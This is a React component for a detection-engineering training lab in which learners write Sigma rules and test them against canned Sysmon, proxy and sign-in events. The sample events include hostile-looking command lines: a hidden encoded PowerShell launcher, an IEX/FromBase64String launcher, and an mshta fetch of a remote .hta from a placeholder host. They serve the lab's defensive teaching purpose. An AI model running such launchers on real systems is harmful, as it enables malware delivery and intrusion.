'use client'

// ============================================================
// Sigma Lab (v25) — the interactive Sigma rule-writing bench the
// DET-401 lessons teach toward. A self-contained Sigma YAML subset:
//   • parse — indentation-based Sigma structure (title, logsource,
//     detection with named selections + modifiers + condition)
//   • evaluate — field matchers (contains/startswith/endswith/re),
//     lists as OR, maps as AND, keywords, conditions
//     (and/or/not, "1 of X*", "all of them", "X of them")
//   • test — run the rule against a canned event set with a goal
//     (fire on malicious, stay silent on benign) and grade the result
// No dependencies: the value is writing the YAML by hand and seeing
// exactly which event fired and why — the detection-engineering loop.
// ============================================================

import { useEffect, useMemo, useState } from 'react'
import {
  AlertTriangle, FlaskConical, Play, CheckCircle2, XCircle, RotateCcw,
  ChevronDown, ChevronUp, ChevronRight, FileCode2,
} from 'lucide-react'
import { cn } from '@/lib/utils'
import { AiButton, AiPanel, useAiTask } from './ai/ai-kit'
import type { SigmaReviewData } from '@/lib/soc/ai-task-types'

/* ---------------- parser + matchers ----------------
 * v202: the parser/evaluator moved to lib/soc/sigma-rule.ts so the
 * Sigma Console (live board) and this Lab (canned events) share ONE
 * implementation. Re-exported here so the existing component imports
 * (and tests/sigma-lab.test.ts) keep their paths. */
import { parseSigmaYaml, matchSelection, evalCondition, matchFieldValue, parseValueList, stripQuotes } from '@/lib/soc/sigma-rule'
import type { SigmaRule, SigmaSelection, ParseResult } from '@/lib/soc/sigma-rule'

// v202: the parser/evaluator lives in lib/soc/sigma-rule.ts (shared with the
// live Sigma Console). Re-export for legacy import paths (tests/sigma-lab.test.ts).
export { parseSigmaYaml, matchSelection, evalCondition, matchFieldValue, parseValueList, stripQuotes }
export type { SigmaRule, SigmaSelection, ParseResult }

/* ---------------- completion persistence (SSR-safe) ---------------- */

const DONE_KEY = 'soc-sigma-lab-done-v1'

function loadDoneScenarios(): Set<string> {
  if (typeof window === 'undefined') return new Set()
  try {
    const raw = window.localStorage.getItem(DONE_KEY)
    if (!raw) return new Set()
    const parsed = JSON.parse(raw)
    if (!Array.isArray(parsed)) return new Set()
    return new Set(parsed.filter((x): x is string => typeof x === 'string'))
  } catch {
    return new Set()
  }
}

function saveDoneScenarios(ids: Set<string>): void {
  if (typeof window === 'undefined') return
  try {
    window.localStorage.setItem(DONE_KEY, JSON.stringify([...ids]))
  } catch {
    /* ignore storage quota errors */
  }
}

/* ---------------- training scenarios ---------------- */

type Ev = Record<string, string | number> & { _id: string; _label: string }

function eventPayload(ev: Ev): Record<string, string | number> {
  const out: Record<string, string | number> = {}
  for (const [k, v] of Object.entries(ev)) {
    if (!k.startsWith('_')) out[k] = v
  }
  return out
}

interface SigmaScenario {
  id: string
  name: string
  brief: string
  goal: string
  mustFire: string[]      // _ids that MUST fire
  mustSilence: string[]   // _ids that must NOT fire
  starter: string         // intentionally imperfect starter YAML
  events: Ev[]
}

const SIGMA_SCENARIOS: SigmaScenario[] = [
  {
    id: 'lolbin',
    name: 'Encoded PowerShell from Office parents',
    brief: 'Sysmon Event ID 1 process creations. Three carry encoded-launcher behavior; two are software-deployment PowerShell you must NOT flag; one is not PowerShell at all.',
    goal: 'Fire on E1, E2, E3 — stay silent on E4, E5, E6.',
    mustFire: ['E1', 'E2', 'E3'],
    mustSilence: ['E4', 'E5', 'E6'],
    starter: `title: Suspicious PowerShell encoded command execution
status: experimental
description: Office parents spawning PowerShell with encoded commands
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    EventID: 1
    Image|endswith: powershell.exe
  condition: selection
falsepositives:
  - software deployment
level: high
`,
    events: [
      { _id: 'E1', _label: 'WINWORD spawned powershell -enc', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', CommandLine: 'powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA' },
      { _id: 'E2', _label: 'EXCEL spawned powershell -enc via FromBase64String', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\EXCEL.EXE', CommandLine: 'powershell.exe -w hidden -c "IEX([System.Text.Encoding]::Unicode.GetString([Convert]::FromBase64String(\'JABjAD0ATgBlAHcALQBPAGIA\')))"' },
      { _id: 'E3', _label: 'mshta fetching remote .hta', EventID: 1, Image: 'C:\\Windows\\System32\\mshta.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE', CommandLine: 'mshta.exe http://cdn-sync.example/payload.hta' },
      { _id: 'E4', _label: 'SCCM deployment PowerShell (benign)', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Windows\\CCM\\SCClient.exe', CommandLine: 'powershell.exe -ExecutionPolicy Bypass -File C:\\Windows\\CCM\\install-app.ps1' },
      { _id: 'E5', _label: 'RMM update PowerShell (benign)', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\RMM\\rmmSvc.exe', CommandLine: 'powershell.exe -Command Get-Service | Out-File C:\\rmm\\health.txt' },
      { _id: 'E6', _label: 'Notepad (irrelevant)', EventID: 1, Image: 'C:\\Windows\\System32\\notepad.exe', ParentImage: 'C:\\Windows\\Explorer.EXE', CommandLine: 'notepad.exe C:\\Users\\analyst\\notes.txt' },
    ],
  },
  {
    id: 'beacon',
    name: 'Low-jitter C2 beaconing vs backup sync',
    brief: 'Proxy flow records. HOST-A beacons to a rare destination at fixed intervals; the backup server talks to its vendor CDN with the same COUNT — only the fields you pick can separate them.',
    goal: 'Fire on F2, F4 — stay silent on F1, F3, F5.',
    mustFire: ['F2', 'F4'],
    mustSilence: ['F1', 'F3', 'F5'],
    starter: `title: Periodic egress beaconing to rare destination
status: experimental
description: workstation beacon pattern vs allowlisted sync
logsource:
  category: proxy
  product: network
detection:
  selection_count:
    connections: 48
  condition: selection_count
falsepositives:
  - backup replication
level: high
`,
    events: [
      { _id: 'F1', _label: 'backup server → vendor CDN (allowlisted)', src_host: 'BKUP-01', dst_domain: 'backup-cdn.vendor.example', dst_ip: '198.51.100.7', connections: 48, avg_interval_s: 300, user_agent: 'backup-agent/2.4' },
      { _id: 'F2', _label: 'WS-3107 → rare domain, fixed 60s', src_host: 'WS-3107', dst_domain: 'cdn-sync.example', dst_ip: '203.0.113.66', connections: 48, avg_interval_s: 60, user_agent: 'Mozilla/5.0 (compatible)' },
      { _id: 'F3', _label: 'WS-1188 → SaaS (many connections, expected)', src_host: 'WS-1188', dst_domain: 'tenant.zoom.example', dst_ip: '198.51.100.200', connections: 240, avg_interval_s: 15, user_agent: 'ZoomClient/6.0' },
      { _id: 'F4', _label: 'WS-2044 → rare domain, fixed 90s', src_host: 'WS-2044', dst_domain: 'metrics-cdn.example', dst_ip: '203.0.113.91', connections: 40, avg_interval_s: 90, user_agent: 'Mozilla/5.0 (compatible)' },
      { _id: 'F5', _label: 'WS-3107 browsing (human timing)', src_host: 'WS-3107', dst_domain: 'news.example', dst_ip: '198.51.100.44', connections: 12, avg_interval_s: 0, user_agent: 'Mozilla/5.0 (Windows NT)' },
    ],
  },
  {
    id: 'spray',
    name: 'Password spray across many accounts',
    brief: 'Identity-provider sign-in events. One source tests one password across many accounts (spray); one source hammers one account (brute force — a different rule); one is the mail relay doing legit AUTH.',
    goal: 'Fire on S1 — stay silent on S2, S3.',
    mustFire: ['S1'],
    mustSilence: ['S2', 'S3'],
    starter: `title: Password spraying against the identity plane
status: experimental
description: one source, many distinct target accounts
logsource:
  category: authentication
  product: entra-id
detection:
  selection:
    result: failure
  condition: selection
falsepositives:
  - mail relay auth
level: high
`,
    events: [
      { _id: 'S1', _label: '185.2.x.x — 41 failures / 38 distinct users', src_ip: '185.2.44.9', result: 'failure', distinct_users: 38, failures: 41, successful_logins: 0 },
      { _id: 'S2', _label: 'relay.corp.example — 500 failures / 1 user', src_ip: '10.20.0.15', result: 'failure', distinct_users: 1, failures: 500, successful_logins: 500 },
      { _id: 'S3', _label: '203.0.113.9 — 12 failures / 1 user (typo lockout)', src_ip: '203.0.113.9', result: 'failure', distinct_users: 1, failures: 12, successful_logins: 0 },
    ],
  },
]

/* ---------------- the component ---------------- */

interface TestOutcome {
  fired: Array<{ ev: Ev; why: string[] }>
  silent: Array<{ ev: Ev; why?: string[] }>
  parseOk: boolean
  parseErrors: string[]
  condError?: string
  pass: boolean
}

export function SigmaLab() {
  const [open, setOpen] = useState(false)
  const [scenarioId, setScenarioId] = useState(SIGMA_SCENARIOS[0].id)
  const [yaml, setYaml] = useState(SIGMA_SCENARIOS[0].starter)
  const [outcome, setOutcome] = useState<TestOutcome | null>(null)
  const [expandedEventIds, setExpandedEventIds] = useState<Set<string>>(() => new Set())
  const [doneIds, setDoneIds] = useState<Set<string>>(() => new Set())
  // v42: the AI detection-engineering coach — reviews the CURRENT yaml
  // against the last run. Socratic by contract: it never writes the
  // solution rule (enforced server-side in the prompt + fallback).
  const coach = useAiTask<SigmaReviewData>('sigma-review')

  useEffect(() => {
    const t = window.setTimeout(() => setDoneIds(loadDoneScenarios()), 0)
    return () => window.clearTimeout(t)
  }, [])

  const scenario = SIGMA_SCENARIOS.find((s) => s.id === scenarioId) ?? SIGMA_SCENARIOS[0]

  const pickScenario = (id: string) => {
    const s = SIGMA_SCENARIOS.find((x) => x.id === id) ?? SIGMA_SCENARIOS[0]
    setScenarioId(id)
    setYaml(s.starter)
    setOutcome(null)
    setExpandedEventIds(new Set())
    coach.clear()
  }

  const toggleEventJson = (id: string) => {
    setExpandedEventIds((prev) => {
      const next = new Set(prev)
      if (next.has(id)) next.delete(id)
      else next.add(id)
      return next
    })
  }

  const askCoach = () => {
    // parse fresh inside the handler — the render memo (parsedPreview)
    // stays a pure render concern for the compiler
    const preview = parseSigmaYaml(yaml)
    void coach.run({
      scenario: scenario.name,
      brief: scenario.brief,
      goal: scenario.goal,
      mustFire: scenario.mustFire,
      mustSilence: scenario.mustSilence,
      yaml,
      fired: outcome?.parseOk ? outcome.fired.map((f) => f.ev._id) : [],
      silent: outcome?.parseOk ? outcome.silent.map((s) => s.ev._id) : scenario.events.map((e) => e._id),
      parseErrors: outcome && !outcome.parseOk ? outcome.parseErrors : preview.ok ? [] : preview.errors,
    })
  }

  const run = () => {
    const parsed = parseSigmaYaml(yaml)
    if (!parsed.ok || !parsed.rule) {
      setOutcome({ fired: [], silent: [], parseOk: false, parseErrors: parsed.errors, pass: false })
      return
    }
    const rule = parsed.rule
    const fired: TestOutcome['fired'] = []
    const silent: TestOutcome['silent'] = []
    let condError: string | undefined
    for (const ev of scenario.events) {
      const perEvent: Record<string, boolean> = {}
      const perEventFields: Record<string, string[]> = {}
      for (const [name, sel] of Object.entries(rule.detection.selections)) {
        const r = matchSelection(sel, ev)
        perEvent[name] = r.hit
        perEventFields[name] = r.fields
      }
      const cond = evalCondition(rule.detection.condition, perEvent)
      if (cond.error && !condError) condError = cond.error
      if (cond.hit) fired.push({ ev, why: Object.entries(perEventFields).filter(([, f]) => f.length).map(([n, f]) => `${n} (${f.join(', ')})`) })
      else silent.push({ ev })
    }
    const firedIds = new Set(fired.map((f) => f.ev._id))
    const pass = scenario.mustFire.every((id) => firedIds.has(id)) && scenario.mustSilence.every((id) => !firedIds.has(id)) && !condError
    setOutcome({ fired, silent, parseOk: true, parseErrors: [], condError, pass })
    if (pass) {
      setDoneIds((prev) => {
        if (prev.has(scenario.id)) return prev
        const next = new Set(prev)
        next.add(scenario.id)
        saveDoneScenarios(next)
        return next
      })
    }
  }

  const parsedPreview = useMemo(() => parseSigmaYaml(yaml), [yaml])
  const completedCount = doneIds.size

  return (
    <div className="rounded-xl border border-sd-cobalt/25 bg-sd-cobalt/[0.03]">
      <button type="button" className="flex w-full items-center gap-2 p-4 text-left" onClick={() => setOpen((v) => !v)}>
        <FlaskConical className="h-4 w-4 shrink-0 text-sd-cobalt-mid" />
        <div className="min-w-0 flex-1">
          <div className="flex flex-wrap items-center gap-2">
            <span className="text-sm font-bold text-sd-ink">Sigma Lab</span>
            <span className="rounded border border-sd-cobalt/40 bg-sd-cobalt/10 px-1.5 py-0.5 font-mono text-[9px] font-bold uppercase text-sd-cobalt-dim dark:text-sd-cobalt-fixed-text">write · run · tune</span>
            {completedCount > 0 ? (
              <span className={cn(
                'inline-flex items-center gap-1 rounded border px-1.5 py-0.5 font-mono text-[9px] font-bold uppercase',
                completedCount === SIGMA_SCENARIOS.length
                  ? 'border-sd-mint/50 bg-sd-mint/15 text-sd-mint-text'
                  : 'border-sd-mint/30 bg-sd-mint/10 text-sd-mint-text',
              )}>
                <CheckCircle2 className="h-2.5 w-2.5" /> {completedCount}/{SIGMA_SCENARIOS.length} solved
              </span>
            ) : null}
          </div>
          <p className="mt-0.5 text-[11px] leading-snug text-sd-sec-mid">Author a real Sigma YAML rule, run it against a canned event set, and tune it until it fires on the malicious events and stays silent on the benign ones — the exact discipline DET-401 teaches.</p>
        </div>
        {open ? <ChevronUp className="h-4 w-4 shrink-0 text-sd-sec-mid" /> : <ChevronDown className="h-4 w-4 shrink-0 text-sd-sec-mid" />}
      </button>

      {open ? (
        <div className="space-y-3 border-t border-sd-cobalt/20 p-4">
          {/* scenario picker */}
          <div className="flex flex-wrap gap-1.5">
            {SIGMA_SCENARIOS.map((s) => {
              const isDone = doneIds.has(s.id)
              return (
                <button key={s.id} type="button" onClick={() => pickScenario(s.id)}
                  className={cn('inline-flex items-center gap-1.5 rounded border px-2.5 py-1 text-[10px] font-bold transition-colors',
                    scenarioId === s.id
                      ? 'border-sd-cobalt/60 bg-sd-cobalt/15 text-sd-cobalt-dim dark:text-sd-cobalt-text'
                      : isDone
                        ? 'border-sd-mint/40 bg-sd-mint/10 text-sd-mint-text hover:border-sd-mint/60'
                        : 'border-sd-line text-sd-sec-mid hover:border-sd-sec-dim hover:text-sd-sec-strong')}>
                  {isDone ? <CheckCircle2 className="h-3 w-3 shrink-0 text-sd-mint" /> : null}
                  <span>{s.name}</span>
                  {isDone ? <span className="rounded bg-sd-mint/20 px-1 text-[8px] uppercase text-sd-mint-text">done</span> : null}
                </button>
              )
            })}
          </div>
          <p className="text-[11px] leading-relaxed text-sd-sec">{scenario.brief}</p>
          <div className="rounded border border-sd-sevhigh-btn/30 bg-sd-sevhigh-btn/5 px-2.5 py-1.5 text-[10.5px] font-semibold text-sd-sevhigh-text dark:text-sd-sevhigh">
            Goal: {scenario.goal}
          </div>

          <div className="grid gap-3 lg:grid-cols-2">
            {/* editor */}
            <div>
              <div className="mb-1 flex items-center justify-between">
                <span className="flex items-center gap-1 text-[10px] font-bold uppercase tracking-wider text-sd-sec-mid"><FileCode2 className="h-3 w-3" /> sigma rule (YAML)</span>
                <button type="button" onClick={() => { setYaml(scenario.starter); setOutcome(null) }}
                  className="inline-flex items-center gap-1 rounded border border-sd-line-soft px-1.5 py-0.5 text-[9px] font-bold uppercase text-sd-sec-mid hover:text-sd-sec-strong">
                  <RotateCcw className="h-2.5 w-2.5" /> reset starter
                </button>
              </div>
              <textarea
                value={yaml}
                onChange={(e) => setYaml(e.target.value)}
                spellCheck={false}
                rows={16}
                className="w-full rounded-lg border border-sd-line-soft bg-sd-base/80 p-3 font-mono text-[11px] leading-relaxed text-sd-ink-2 focus:border-sd-cobalt/60 focus:outline-none"
              />
              {!parsedPreview.ok ? (
                <ul className="mt-1.5 space-y-0.5">
                  {parsedPreview.errors.slice(0, 4).map((e, i) => (
                    <li key={i} className="flex items-start gap-1 font-mono text-[9.5px] text-sd-sevcrit"><XCircle className="mt-0.5 h-2.5 w-2.5 shrink-0" /> {e}</li>
                  ))}
                </ul>
              ) : (
                <p className="mt-1.5 font-mono text-[9.5px] text-sd-mint">YAML parsed ✓ · {Object.keys(parsedPreview.rule?.detection.selections ?? {}).length} selection(s) · condition: {parsedPreview.rule?.detection.condition}</p>
              )}
            </div>

            {/* runner */}
            <div>
              <div className="mb-1 flex items-center justify-between">
                <span className="text-[10px] font-bold uppercase tracking-wider text-sd-sec-mid">test run — {scenario.events.length} events</span>
                <div className="flex items-center gap-1.5">
                  <AiButton onClick={askCoach} busy={coach.busy} label="AI rule coach" className="h-7 border-sd-cobalt/40 text-sd-cobalt-fixed-text hover:border-sd-cobalt-mid/70 hover:text-sd-cobalt-text" />
                  <button type="button" onClick={run}
                    className="inline-flex items-center gap-1.5 rounded bg-sd-cobalt-btn-deep px-3 py-1.5 text-[11px] font-bold text-sd-on-cobalt transition-colors hover:bg-sd-cobalt-btn">
                    <Play className="h-3 w-3" /> Validate &amp; run
                  </button>
                </div>
              </div>

              {outcome ? (
                outcome.parseOk ? (
                  outcome.condError ? (
                    <div className="mb-2 rounded border border-sd-sevcrit-btn/40 bg-sd-sevcrit-btn/10 px-2.5 py-1.5 font-mono text-[10px] text-sd-sevcrit-soft">condition error: {outcome.condError}</div>
                  ) : (
                    <div className={cn('mb-2 rounded border px-2.5 py-1.5 text-[11px] font-bold',
                      outcome.pass ? 'border-sd-mint/50 bg-sd-mint/10 text-sd-mint-text' : 'border-sd-sevhigh-btn/50 bg-sd-sevhigh-btn/10 text-sd-sevhigh-text dark:text-sd-sevhigh')}>
                      {outcome.pass ? '✓ PASS — fires exactly on the malicious set' : '○ Not there yet — compare fired vs goal'}
                    </div>
                  )
                ) : (
                  <div className="mb-2 rounded border border-sd-sevcrit-btn/40 bg-sd-sevcrit-btn/10 p-2.5">
                    <div className="text-[11px] font-bold text-sd-sevcrit">YAML did not parse</div>
                    <ul className="mt-1 space-y-0.5">
                      {outcome.parseErrors.map((e, i) => <li key={i} className="font-mono text-[9.5px] text-sd-sevcrit-soft">{e}</li>)}
                    </ul>
                  </div>
                )
              ) : (
                <div className="mb-2 rounded border border-dashed border-sd-line px-3 py-2 text-[10.5px] text-sd-sec-mid">
                  The starter rule is deliberately too broad — expand any event row below to inspect its raw JSON field names before running.
                </div>
              )}

              <div className="max-h-72 space-y-1 overflow-y-auto pr-1">
                {scenario.events.map((ev) => {
                  const hasRun = !!outcome?.parseOk
                  const f = hasRun ? outcome.fired.find((x) => x.ev._id === ev._id) : undefined
                  const isExpanded = expandedEventIds.has(ev._id)
                  return (
                    <div
                      key={ev._id}
                      className={cn(
                        'rounded border font-mono text-[10px]',
                        hasRun && f ? 'border-sd-sevcrit-btn/40 bg-sd-sevcrit-btn/[0.07]' : 'border-sd-line bg-sd-base/50',
                      )}
                    >
                      <button
                        type="button"
                        onClick={() => toggleEventJson(ev._id)}
                        aria-expanded={isExpanded}
                        className="flex w-full items-center gap-1.5 px-2.5 py-1.5 text-left hover:bg-sd-surface/50"
                      >
                        {isExpanded
                          ? <ChevronDown className="h-3 w-3 shrink-0 text-sd-sec-dim" />
                          : <ChevronRight className="h-3 w-3 shrink-0 text-sd-sec-dim" />}
                        {hasRun ? (
                          <span title={f ? 'rule fired' : 'silent'} className="inline-flex">
                            {f
                              ? <AlertTriangle className="h-3 w-3 shrink-0 text-sd-sevhigh" />
                              : <CheckCircle2 className="h-3 w-3 shrink-0 text-sd-sec-dim" />}
                          </span>
                        ) : null}
                        <span className="font-bold text-sd-sec-strong">{ev._id}</span>
                        <span className="min-w-0 flex-1 truncate text-sd-sec">{ev._label}</span>
                        {hasRun ? (
                          <span className={cn('shrink-0 text-[8.5px] font-bold uppercase', f ? 'text-sd-sevcrit' : 'text-sd-sec-dim')}>
                            {f ? 'FIRED' : 'silent'}
                          </span>
                        ) : (
                          <span className="shrink-0 text-[8.5px] uppercase text-sd-sec-dim">json</span>
                        )}
                      </button>
                      {hasRun && f ? (
                        <div className="border-t border-sd-sevcrit-btn/20 px-2.5 py-1 pl-7 text-[9px] text-sd-sec-mid">
                          matched: {f.why.join(' + ')}
                        </div>
                      ) : null}
                      {isExpanded ? (
                        <pre className="overflow-x-auto border-t border-sd-line/80 bg-sd-base/90 p-2 text-[9.5px] leading-relaxed text-sd-ink-2">
                          {JSON.stringify(eventPayload(ev), null, 2)}
                        </pre>
                      ) : null}
                    </div>
                  )
                })}
              </div>

              <p className="mt-2 text-[9.5px] leading-relaxed text-sd-sec-dim">
                Tuning hints: value modifiers (<span className="font-mono">|contains</span>, <span className="font-mono">|endswith</span>, <span className="font-mono">|re</span>) tighten a field; lists are OR, fields are AND; <span className="font-mono">1 of sel_*</span> and <span className="font-mono">all of them</span> compose selections. A rule that fires on the benign rows needs a precondition, not a lower threshold.
              </p>

              {coach.data || coach.error ? (
                <AiPanel
                  title="AI rule coach"
                  busy={coach.busy}
                  error={coach.error}
                  source={coach.source}
                  onRetry={askCoach}
                  onClose={coach.clear}
                  note="socratic — it coaches, never writes the rule"
                >
                  {coach.data ? (
                    <div className="space-y-2">
                      <p className="text-[11.5px] leading-relaxed text-sd-sec-strong">{coach.data.read}</p>
                      {coach.data.gaps.length ? (
                        <ul className="space-y-1.5">
                          {coach.data.gaps.map((g, i) => (
                            <li key={i} className="flex items-start gap-1.5 text-[11px] leading-relaxed text-sd-sec">
                              <span className="mt-1 h-1 w-1 shrink-0 rounded-full bg-sd-cobalt-mid" /> {g}
                            </li>
                          ))}
                        </ul>
                      ) : null}
                      <div className="rounded border border-sd-cobalt/30 bg-sd-cobalt/[0.06] px-2.5 py-1.5 text-[11px] font-semibold text-sd-cobalt-dim dark:text-sd-cobalt-text">
                        Next: {coach.data.next}
                      </div>
                      {coach.data.concepts.length ? (
                        <div className="flex flex-wrap gap-1">
                          {coach.data.concepts.map((c, i) => (
                            <span key={i} className="rounded border border-sd-line-soft/80 bg-sd-surface/60 px-1.5 py-0.5 font-mono text-[9px] text-sd-sec-mid">{c}</span>
                          ))}
                        </div>
                      ) : null}
                    </div>
                  ) : null}
                </AiPanel>
              ) : null}
            </div>
          </div>
        </div>
      ) : null}
    </div>
  )
}
